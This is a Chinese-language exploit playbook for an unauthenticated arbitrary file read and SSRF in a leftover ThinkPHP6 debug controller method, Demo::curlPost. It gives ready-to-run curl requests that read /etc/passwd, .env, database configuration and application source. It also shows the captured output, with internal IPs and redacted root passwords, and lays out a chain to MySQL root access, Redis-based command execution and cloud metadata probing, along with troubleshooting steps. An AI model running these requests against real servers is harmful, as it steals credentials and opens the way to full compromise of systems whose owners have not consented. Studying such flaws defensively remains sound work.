# ThinkPHP6 Demo::curlPost 未授权 file:// 任意文件读取（vuln_class: server-side request validation）

## 0. 一句话原理
生产残留的调试控制器 `app\controller\Demo` 中，helper 方法 `curlPost($url, $header, $data)`
是 **public** 且无鉴权；ThinkPHP6 的「控制器/方法」路由把它直接暴露成 `/Demo/curlPost`。
方法内部用 curl 请求 `$url` 但 **没有限制协议**，于是 `url=file:///任意绝对路径`
就是把服务器本地文件读进响应体。一次读取即可拿到 `.env` / `config/database.php`
里的数据库与 Redis 口令。

## 1. 前置条件
- `/Demo/curlPost` 对外可达（无需任何账号、Cookie、Authorization、CSRF token）。
- ThinkPHP 自动路由可用（默认可用；方法名大小写与原方法一致）。
- 服务端 PHP 的 curl 扩展可用，且代码未设 `CURLOPT_PROTOCOLS` 白名单、未在
  `disable_functions` 中禁 `curl_exec`。
- `open_basedir` 若开了会限制可读目录，先用 `/etc/passwd` 判断是否受限。

## 2. 请求
> `-g` 必须加：curl 默认把 `[]` 当通配符。`header[]`/`data` 建议恒定带上，
> 部分实现里两者为空会先报错或返回空 body。

```bash
# ① 阴性对照：证明 action 真实存在，排除统一兜底页
curl -g -sS -o /dev/null -w '%{http_code}\n' "http://<HOST>/Demo/zzz"
# 期望 404 + <h1>方法不存在:app\controller\Demo->zzz()</h1>

# ② 最小确认
curl -g -sS "http://<HOST>/Demo/curlPost?url=file:///etc/passwd&header[]=X-Test:%20a&data=abc"
# 200，body 首行 root:x:0:0:root:/root:/bin/bash

# ③ 取应用配置（凭据就在这里）
curl -g -sS "http://<HOST>/Demo/curlPost?url=file:///home/<user>/.env&header[]=X-Test:%20a&data=abc"
curl -g -sS "http://<HOST>/Demo/curlPost?url=file:///home/<user>/app/config/database.php&header[]=X-Test:%20a&data=abc"

# ④ 源码级情报（.env / 配置里有 key/iv/sign_key 时，源码能给出全部 action）
curl -g -sS "http://<HOST>/Demo/curlPost?url=file:///home/<user>/app/controller/Demo.php&header[]=X-Test:%20a&data=abc" -o Demo.php
```

若目标带框架前端/反代，注意：
- 路径参数里的 `://` 建议编码为 `%3A%2F%2F`（或用 `--data-urlencode`）；
- 有系统代理时加 `--noproxy '*'`，否则可能落到 CDN 返回首页（假阴性）。

## 3. 判据
成立需同时满足：
1. `/Demo/zzz` 返回 404「方法不存在」，说明不是统一兜底页；
2. `/Demo/curlPost?url=file:///etc/passwd` 返回 200 且 body 含 `root:x:0:0:root:/root:/bin/bash`；
3. 换一个业务文件（`.env`）仍返回其真实内容（不是固定回显）。

只返回 200 但 body 为空、或只有框架异常页 → 不成立，换路径/换协议。

## 4. 实测回显形态（本环境）
- `/etc/passwd`：200，首行 `root:x:0:0:root:/root:/bin/bash`。
- `/home/<user>/.env`：200，393 字节，形如
  ```
  APP_DEBUG = true
  [DATABASE]
  hostname = 192.168.100.206
  username = root
  password = <REDACTED>
  [PROJECT]
  redis_host = 192.168.100.206
  redis_password = <REDACTED>
  ```
- `app/controller/Demo.php`：200，22776 字节 / 804 行，完整 PHP 源码，
  含 `public $key / $iv / $sign_key / $domain` 及全部 action。
- 阴性对照 `/Demo/zzz`：404 `h1 方法不存在:app\controller\Demo->zzz()`。

## 5. 影响链
`.env` 中的数据库账号口令 → 直连目标公网 MySQL 3306（本环境 root 口令一次命中，
见条目 `mysql-3306-env-leaked-root-single-shot-dblib-read-webshell-b`），
从而拿到全库读取 + SUPER/FILE 权限 → 达成「数据库读写」；
Redis 口令可用于内网 Redis（若 6379 段可达，可进一步写计划任务/主从复制拿命令执行）。

## 6. 失败常见原因（逐条排查，别瞎扫）
1. `url` 未编码，`http://` / `file://` 的 `://` 被截断；
2. curl 未加 `-g`，`header[]` 里的 `[]` 被展开报错；
3. `open_basedir` 限制了可读范围 → `/etc/passwd` 也读不到，改读 docroot 内文件；
4. `disable_functions` 禁了 `curl_exec`/`curl_init` → 整个方法不可用，换点；
5. 代码设了 `CURLOPT_PROTOCOLS`（仅 http/https）→ `file://` 抛
   "Protocol \"file\" not supported"，此时该点仍可当纯 SSRF 用；
6. 路由策略不同：试 `/Demo/curlpost`、`/demo/curlPost`、`?s=Demo/curlPost`；
7. 站点有 SPA 回落 / 统一兜底页 → `/Demo/zzz` 也 200 同页面，此路不通。

## 7. 同原语的横向用法
同一 public 方法也是通用 SSRF 出口（`url=http://127.0.0.1:<port>/`、
`url=http://<内网IP>:<port>/`），可用于内网端口/服务探测；对云元数据
`http://169.254.169.254/...` 多数云已要求特定 Header，需试。

## 8. 脱敏说明
上述回显中的数据库口令、Redis 口令、key/iv 均已替换为 `<REDACTED>`；
复现时由目标现场返回，勿把真实口令写回任何文件或工单。
